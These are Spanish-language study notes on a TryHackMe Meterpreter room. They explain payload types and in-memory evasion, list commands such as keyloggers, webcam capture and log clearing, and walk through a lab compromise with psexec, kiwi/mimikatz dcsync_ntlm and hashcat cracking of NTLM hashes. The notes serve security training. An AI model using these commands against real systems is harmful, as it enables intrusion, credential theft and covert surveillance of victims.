---
title: Meterpreter
nav_order: 8
---

# Meterpreter

Room de TryHackMe sobre Meterpreter, el payload estrella de Metasploit.

## Mapa mental (cómo encaja todo)
La historia en una frase: **querés controlar una máquina ajena → le hacés ejecutar un payload → el mejor payload es Meterpreter → cuando se ejecuta y te llama de vuelta, se abre una sesión → desde esa sesión hacés lo que quieras.** Todo lo demás son detalles de esa historia.

Las 4 piezas y cómo se conectan:
```
1. ¿CÓMO HAGO QUE LA VÍCTIMA EJECUTE MI CÓDIGO?
     Opción A: EXPLOIT              Opción B: MSFVENOM
     (uso una vulnerabilidad)       (fabrico un archivo payload)
     ej. EternalBlue                ej. shell.elf
                 │ ambos entregan un... │
                 ▼                      ▼
2. PAYLOAD = el código que corre en la víctima
     El mejor es METERPRETER (agente con superpoderes)
                 │ la víctima "llama de vuelta" → lo atrapa el HANDLER
                 ▼
3. SESIÓN METERPRETER (prompt: meterpreter >)
     Ya estás adentro. Es tu "casa" en la víctima.
                 │
                 ▼
4. POST-EXPLOTACIÓN = qué hacés ya estando adentro
     hashdump, migrate, subir/bajar archivos, escalar privilegios, etc.
```

Las dos rooms que hice son la **misma historia**; solo cambió la pieza 1 (cómo entré):

| Lo que hice | Qué pieza es |
|---|---|
| Room "Blue": usé EternalBlue | Pieza 1, opción A (exploit) |
| Me cayó la sesión sola | el exploit ya traía Meterpreter de payload (pieza 2) |
| `hashdump` del usuario pirate | Pieza 4 (post-explotación) |
| Task 6: armé `shell.elf` con msfvenom | Pieza 1, opción B (msfvenom) |
| Handler + ejecutar el .elf | el handler atrapó la conexión → pieza 3 |
| `run post/linux/gather/hashdump` | Pieza 4 otra vez |

Dónde encajan los detalles que marean:
- **inline vs staged:** formato de envío del payload (pieza 2). Todo en un paso, o en dos (stager + resto). No cambia la historia.
- **reverse vs bind:** quién llama a quién. *reverse* = la víctima me llama a mí (lo normal). *bind* = yo me conecto a la víctima.
- **versiones de Meterpreter** (linux/windows/php/python…): elijo la que encaje con la víctima. Un Meterpreter de Python no sirve si la víctima no tiene Python.
- **getpid / ps / tasklist / migrate:** todo pieza 4, cosas que hago ya estando adentro, sobre el proceso donde vive mi Meterpreter.

El concepto que une todo: **atacante ⇄ víctima**. Lo que fabrico con msfvenom y lo que configuro en el handler son **dos puntas del mismo cable** (payload, LHOST y LPORT tienen que coincidir). El atacante espera (handler), la víctima llama (payload reverse), se abre la sesión.

## Qué es
- Es un **payload** de Metasploit: lo que recibís cuando "cae la sesión" tras explotar un target. No es una shell común, sino un **agente** que corre en la víctima y te da comandos potentes para interactuar con el sistema, archivos y procesos.
- Funciona como arquitectura **command & control (C2)**: Meterpreter es el agente plantado en la víctima; vos lo manejás a distancia desde tu máquina.
- Tiene varias versiones según el sistema objetivo (distintas funcionalidades).

## Cómo funciona (y por qué es sigiloso)
- **Vive en memoria (RAM), no toca el disco.** No escribe ningún `meterpreter.exe` en la víctima. Como la mayoría de los antivirus escanean archivos nuevos en disco, al no haber archivo, Meterpreter se ve a lo sumo como un **proceso en ejecución**, no como un archivo escaneable.
- **Se inyecta dentro de un proceso existente.** No corre como proceso propio: se mete en uno legítimo que ya está corriendo. Por eso en la lista de procesos no aparece "meterpreter", sino el nombre del proceso anfitrión.
- **Comunicación cifrada (TLS).** El canal víctima ↔ atacante va encriptado (mismo cifrado que HTTPS), así los **IDS/IPS** (sistemas que vigilan el tráfico de red) no pueden leer qué hacés, salvo que la organización inspeccione su tráfico HTTPS.
- **No es invisible.** Los antivirus modernos **sí** reconocen Meterpreter. Esto le da "cierto grado de sigilo", no invisibilidad total.

## Procesos y PIDs (comandos de demostración)
- **`getpid`** — devuelve el PID (Process ID) con el que corre tu Meterpreter. Todo proceso en Linux/Windows tiene un ID único; el SO lo usa para identificar y manejar procesos.
- **`ps`** — lista todos los procesos de la víctima. Columnas: `PID`, `PPID` (ID del proceso padre), `Name`, `Arch`, `Session`/`User`, `Path`.
  - El truco del sigilo: si tu `getpid` dio (ej.) `1304`, al buscar ese PID en `ps` no ves "meterpreter.exe" sino un proceso legítimo (ej. `spoolsv.exe`), porque Meterpreter se inyectó ahí dentro.
- **`tasklist /m /fi "pid eq <PID>"`** (desde una shell de Windows) — lista las **DLLs** (librerías) que carga ese proceso. Ni ahí aparece un `meterpreter.dll`: solo DLLs normales de Windows. Meterpreter queda fundido en el proceso legítimo.

**Las 3 capas de sigilo a ojo desnudo:**

| Dónde mirás | Qué ves | Qué NO ves |
|---|---|---|
| Lista de procesos (`ps`) | un proceso legítimo (ej. `spoolsv.exe`) | meterpreter.exe |
| DLLs del proceso (`tasklist /m`) | DLLs normales de Windows | meterpreter.dll |
| Tráfico de red (IDS/IPS) | tráfico TLS cifrado | qué comandos corrés |

> Relacionado: el comando `migrate` mueve tu Meterpreter de un proceso a otro → útil para esconderse mejor, ganar estabilidad (migrar a un proceso de larga vida para no perder la sesión) o cambiar de usuario/privilegios.

## Versiones de Meterpreter (cuál elegir)
- No hay un solo Meterpreter: hay muchas versiones y hay que elegir la que encaje con el entorno de la víctima.
- **Repaso inline vs staged:**
  - **Inline / single:** payload completo en un solo paso. Más grande, autosuficiente.
  - **Staged:** en dos pasos. Primero un **stager** chico que, una vez adentro, pide el resto del payload. Payload inicial más chico (útil con poco espacio para inyectar).
- **Listar versiones disponibles:** `msfvenom --list payloads | grep meterpreter`.
- **Leer los nombres (barra vs guión bajo):**
  - `linux/x86/meterpreter/reverse_tcp` → **staged** (barra `/`; la descripción dice "staged").
  - `linux/x86/meterpreter_reverse_tcp` → **inline/stageless** (guión bajo `_`; la descripción dice "stageless").
  - La parte final indica el tipo de conexión: `reverse_tcp`, `reverse_http`, `reverse_https`, `bind_tcp`, etc.
- **Plataformas disponibles:** Android, Apple iOS, Java, Linux, OSX, PHP, Python, Windows.
- **Los 3 factores para elegir la versión:**
  1. **SO del target:** ¿Linux, Windows, Mac, Android? (define la plataforma).
  2. **Componentes disponibles:** ¿tiene Python? ¿es un sitio PHP? Si no hay intérprete, ese payload no corre.
  3. **Tipo de conexión de red:** ¿TCP crudo permitido? ¿solo HTTPS de salida? ¿IPv6 menos vigilado? Define si usás `reverse_tcp`, `reverse_https`, etc.
- **Idea de fondo:** primero reconocés el terreno, después elegís el arma. Un payload que el target no puede ejecutar (o cuya conexión bloquea el firewall) no sirve.

## Dos formas de obtener Meterpreter
Hay dos caminos para terminar con una sesión Meterpreter en la víctima, y se diferencian en cuánta libertad tenés para elegir la versión del payload:

1. **Lo fabricás vos con msfvenom** (payload standalone, como el `.elf` de la Task 6). Libertad total: elegís cualquier versión compatible con el target.
2. **Te lo da un exploit.** Muchos exploits traen un Meterpreter "de fábrica". Tu elección queda limitada a los payloads que ese exploit soporta.

**Ejemplo (el exploit trae un payload por defecto):**
```
msf6 > use exploit/windows/smb/ms17_010_eternalblue
[*] Using configured payload windows/x64/meterpreter/reverse_tcp
```
Apenas cargás EternalBlue, Metasploit ya le asignó `windows/x64/meterpreter/reverse_tcp` sin que vos hicieras nada. (Por eso en la room "Blue" la sesión Meterpreter salió "gratis".)

**Ver los payloads que ese exploit permite:**
```
show payloads
```
Dentro de un exploit, este comando lista **solo los compatibles** con ese módulo (no todos los del mundo). Aparecen numerados.

**Cambiar el payload** (si no querés el default):
```
set payload <número o nombre>
```
Ej.: `set payload 6` o `set payload windows/x64/meterpreter/bind_ipv6_tcp`.

| Camino | Libertad de elección |
|---|---|
| msfvenom (standalone) | Total — cualquier versión compatible con el target |
| Exploit module | Limitada — solo lo que el exploit soporta (`show payloads`) |

## El comando `help` y las categorías
- **`help`** (dentro de `meterpreter >`) lista todos los comandos disponibles en esa sesión, agrupados por categoría.
- **Conviene usarlo siempre:** cada versión de Meterpreter (Windows, Linux, PHP…) tiene comandos distintos. `help` te dice qué podés hacer en esa víctima en particular.
- **Los comandos NO tocan el disco:** son herramientas ya incluidas en Meterpreter; corren en la víctima sin cargar scripts ni ejecutables extra (mantiene el sigilo).
- **3 tipos de herramientas que ofrece Meterpreter:**
  1. **Built-in commands** (los que lista `help`).
  2. **Meterpreter tools** (más específicas).
  3. **Meterpreter scripting** (scripts para automatizar).
- **Categorías de `help` (versión Windows):**
  - **Core** — manejo de sesión (`background`, `help`, `close`).
  - **File system** — archivos (`ls`, `cd`, `cat`, `download`, `upload`).
  - **Networking** — red (`ipconfig`, `portfwd`, `route`).
  - **System** — sistema (`getpid`, `ps`, `migrate`, `shell`, `sysinfo`).
  - **User interface** — capturar teclas/pantalla.
  - **Webcam** — cámara. **Audio output** — audio.
  - **Elevate** — escalar privilegios (`getsystem`).
  - **Password database** — hashes (`hashdump`).
  - **Timestomp** — modificar fechas de archivos (anti-forense, borrar rastros).
- **Ojo:** esa lista es de la versión Windows. En otras versiones las categorías y comandos cambian → por eso siempre `help` primero.

## Comandos de Meterpreter (catálogo completo)
Agrupados por intención. Que un comando aparezca en `help` **no garantiza que funcione**: depende del hardware y config real de la víctima (ej. `webcam_snap` falla sin cámara; los de escritorio fallan sin entorno gráfico).

**Core (manejo de sesión)**
- `background` — manda la sesión actual al fondo
- `exit` — termina la sesión Meterpreter
- `guid` — GUID (identificador único) de la sesión
- `help` — menú de ayuda
- `info` — info sobre un módulo Post
- `irb` — abre una shell Ruby interactiva en la sesión
- `load` — carga extensiones de Meterpreter (ej. `load kiwi`)
- `migrate` — mueve Meterpreter a otro proceso (sigilo/estabilidad)
- `run` — ejecuta un script o módulo Post (ej. `run post/linux/gather/hashdump`)
- `sessions` — cambia rápido a otra sesión

**File system (archivos)**
- `cd` — cambiar de directorio
- `ls` (o `dir`) — listar archivos del directorio actual
- `pwd` — mostrar el directorio actual
- `edit` — editar un archivo
- `cat` — mostrar el contenido de un archivo
- `rm` — borrar un archivo
- `search` — buscar archivos (ej. `search -f flag.txt`)
- `upload` — subir un archivo/directorio a la víctima
- `download` — bajar un archivo/directorio de la víctima

**Networking (red)**
- `arp` — cache ARP del host
- `ifconfig` — interfaces de red de la víctima
- `netstat` — conexiones de red
- `portfwd` — reenvía un puerto local a un servicio remoto (clave para pivoting)
- `route` — ver/modificar la tabla de ruteo

**System (sistema)**
- `clearev` — limpia los logs de eventos (anti-forense)
- `execute` — ejecuta un comando
- `getpid` — PID del proceso actual de Meterpreter
- `getuid` — usuario con el que corre Meterpreter
- `kill` — mata un proceso (por PID)
- `pkill` — mata procesos por nombre
- `ps` — lista procesos en ejecución
- `reboot` — reinicia la máquina remota
- `shell` — cae en una shell del sistema
- `shutdown` — apaga la máquina remota
- `sysinfo` — info del sistema remoto (SO, etc.)

**Otros (aparecen en distintas categorías del `help`)**
- `idletime` — segundos que el usuario remoto lleva inactivo
- `keyscan_start` / `keyscan_dump` / `keyscan_stop` — keylogger (iniciar / volcar / detener captura de teclas)
- `screenshare` — ver el escritorio remoto en vivo
- `screenshot` — captura de pantalla del escritorio
- `record_mic` — graba audio del micrófono por X segundos
- `webcam_chat` — inicia un videochat
- `webcam_list` — lista webcams
- `webcam_snap` — foto desde la webcam
- `webcam_stream` — stream de video de la webcam
- `getsystem` — intenta escalar privilegios a SYSTEM/local system
- `hashdump` — vuelca la base SAM (hashes de Windows)

> **Flujo práctico al caer en una sesión:** `sysinfo` + `getuid` para ubicarte → `help` para ver qué tenés disponible en esa víctima. No hace falta memorizar la lista.

## Comandos clave en detalle (migrate, hashdump, search, shell)

### `migrate` — mudar Meterpreter a otro proceso
```
meterpreter > migrate 716
[*] Migrating from 1304 to 716...
[*] Migration completed successfully.
```
- Se usa el PID del proceso destino (sacado de `ps`).
- **Para qué sirve:**
  1. **Estabilidad** — si el proceso actual se cierra, perdés la sesión; migrar a uno de larga vida te mantiene vivo.
  2. **Espionaje dirigido** — migrar a `notepad.exe`/`word.exe` y usar `keyscan_start`/`keyscan_dump` para capturar teclas (keylogger).
  3. **Sigilo** — meterte en un proceso que no llame la atención.
- **⚠️ Advertencia clave:** si migrás de un proceso de alto privilegio (ej. SYSTEM) a uno de menor privilegio (ej. webserver), **perdés esos privilegios y puede que no los recuperes.** Mirá la columna `User` del `ps` antes de migrar.

### `hashdump` — volcar hashes (Windows)
```
Jon:1000:aad3b435b51404eeaad3b435b51404ee:ffb43f0de35be4d9917ac0cc8ad57f8d:::
```
- Vuelca la base **SAM** (Security Account Manager), donde Windows guarda las contraseñas. Formato **NTLM**.
- Formato de línea: `usuario:RID:LM:NTLM:::` → el 4º campo (NTLM) es el que importa.
- **Qué hacés con los hashes:**
  - No se "descifran" matemáticamente (one-way).
  - Recuperar la contraseña con **bases NTLM online** o **rainbow tables**.
  - **Pass-the-Hash:** autenticarte en otros sistemas de la red con el hash, sin conocer la contraseña (movimiento lateral).

### `search` — buscar archivos
```
meterpreter > search -f flag2.txt
Found 1 result...
    c:\Windows\System32\config\flag2.txt (34 bytes)
```
- `-f` → buscar por nombre de archivo.
- CTF: encontrar flags rápido. Pentest real: buscar configs o archivos de usuario con credenciales.

### `shell` — shell nativa del sistema
```
meterpreter > shell
...
C:\Windows\system32>
```
- Da una shell común (cmd en Windows, bash en Linux) para comandos nativos que Meterpreter no tiene.
- **Volver a Meterpreter:** `CTRL+Z`.

## Herramientas de post-explotación y `load`
- Meterpreter trae comandos, pero con **`load`** le agregás **extensiones** con más herramientas. Después de cada `load`, correr `help` muestra los comandos nuevos.
- **Cargar Python:** `load python` → luego `python_execute "print('...')"` corre Python en la víctima.
- **Cargar Kiwi (mimikatz):** `load kiwi` → la herramienta rey para robar credenciales en Windows.
- **Los 4 objetivos de la post-explotación:**
  1. Recolectar más info del sistema.
  2. Buscar cosas jugosas (archivos, credenciales, otras interfaces de red).
  3. Escalar privilegios.
  4. Movimiento lateral (saltar a otras máquinas de la red).
- **Comandos de Kiwi/mimikatz (los más potentes):**
  - `creds_all` — vuelca TODAS las credenciales (parseadas).
  - `creds_msv` (LM/NTLM), `creds_wdigest`, `creds_kerberos`, `creds_ssp`, `creds_tspkg`.
  - `lsa_dump_sam` / `lsa_dump_secrets` — vuelca secretos de LSA.
  - `dcsync` / `dcsync_ntlm` — sacar hashes de un Domain Controller (ataque en dominios AD).
  - `golden_ticket_create` — crear un golden ticket de Kerberos (persistencia total en un dominio).
  - `wifi_list` / `wifi_list_shared` — contraseñas WiFi guardadas.
  - `password_change` — cambiar contraseña/hash de un usuario.
  - Idea: **kiwi = robar credenciales en Windows a otro nivel.**

## Práctica: compromiso inicial por SMB con psexec (Task 4)
- **psexec:** técnica para ejecutar código en Windows usando **credenciales válidas** sobre SMB. Con usuario+password no hace falta explotar ninguna vuln: te "logueás" y cae una sesión.
- Módulo: `exploit/windows/smb/psexec`.
- Opciones típicas: `RHOSTS` (IP víctima), `SMBUser`, `SMBPass`, `LHOST` (atacante) y el payload.

## Práctica: recorrido de post-explotación (Task 4)
Víctima Windows "Win4Meterpreter" (que resultó ser un **Domain Controller** del dominio FLASH). Compromiso inicial por SMB con credenciales `ballen` / `Password1`.

### 1. Acceso inicial con psexec
```
use exploit/windows/smb/psexec
set RHOSTS <IP_víctima>
set SMBUser ballen
set SMBPass Password1
set LHOST <IP_atacante>
exploit
```
Si las credenciales son válidas, se autentica por SMB y cae un `meterpreter >`. (psexec = entrar con la llave, no forzar la cerradura).

### 2. Info del sistema (computer name y dominio)
```
sysinfo
```
- `Computer:` → nombre de la máquina.
- `Domain:` → dominio (ej. FLASH). Un dominio = varias máquinas administradas en conjunto por un Domain Controller.
- **Dato clave:** `sysinfo` es un comando **de Meterpreter**, no de Windows. En el prompt `meterpreter >` solo corren comandos de Meterpreter; para comandos nativos (`hostname`, etc.) hay que bajar con `shell` (y volver con `CTRL+Z`).

### 3. Enumerar shares (recursos compartidos)
```
run post/windows/gather/enum_shares
```
- Descartar los del sistema: `C$`, `ADMIN$`, `IPC$`, `print$`, y en un DC también `SYSVOL` y `NETLOGON` (tienen `Remark: Logon server share` y rutas dentro de `C:\Windows`).
- El share creado por un usuario es el que **no** está en esa lista y vive en una ruta personalizada (ej. `C:\Shares\speedster`).
- Bonus: la salida muestra el computer name (`Running module against ACME-TEST`) y confirma el dominio (`FLASH.local` en las rutas).

### 4. Sacar el hash NTLM de un usuario del dominio
```
getuid          # confirmar que soy NT AUTHORITY\SYSTEM
hashdump        # en un DC FALLA: "priv_passwd_get_sam_hashes: Incorrect function"
```
`hashdump` lee la **SAM local**, pero en un DC los usuarios están en **Active Directory** (NTDS.dit). Solución: **kiwi (mimikatz)**.
```
load kiwi
dcsync_ntlm jchambers
```
`dcsync` se hace pasar por otro DC y le pide el hash al Active Directory. En la salida, el campo `NTLM Hash` es la respuesta. El hash sirve para **Pass-the-Hash** (autenticar en otras máquinas sin la contraseña).

### 5. Crackear el hash a texto plano
- **Lo que funcionó acá:** pegué el hash NTLM en **https://crackstation.net/** y devolvió la contraseña en texto plano al instante (el hash estaba en sus rainbow tables).
- **Online en general:** crackstation.net / hashes.com (buscan en rainbow tables; sirve si la password es común).
- **Local con hashcat** (modo NTLM = 1000):
  ```
  echo '<hash_NTLM>' > hash.txt
  hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt
  hashcat -m 1000 hash.txt --show   # ver el resultado
  ```

### 6. Buscar archivos (ej. secrets.txt)
```
search -f secrets.txt            # busca en TODO el disco (lento pero infalible; no cortar con CTRL+C)
search -d c:\\Users -f secrets.txt   # acotar a una carpeta (más rápido)
search -f secret*                # comodín por si el nombre varía
```
- Navegación manual (a veces más rápido que la búsqueda): `pwd`, `ls`, `cd <carpeta>`, `cd ..`.
- Carpetas a mirar en Windows: `C:\Users\<user>\{Desktop,Documents,Downloads}`, `C:\Shares`, `C:\inetpub\wwwroot` (raíz del servidor web IIS — jugosa). Ignorar `Windows`, `Program Files`, `ProgramData`, etc.
- Ojo con señuelos: a veces hay un archivo trampa (ej. `realsecret.txt`) y el verdadero en otro lado.
- Rutas con espacios → comillas: `search -d "c:\\Program Files" -f x.txt`.

---
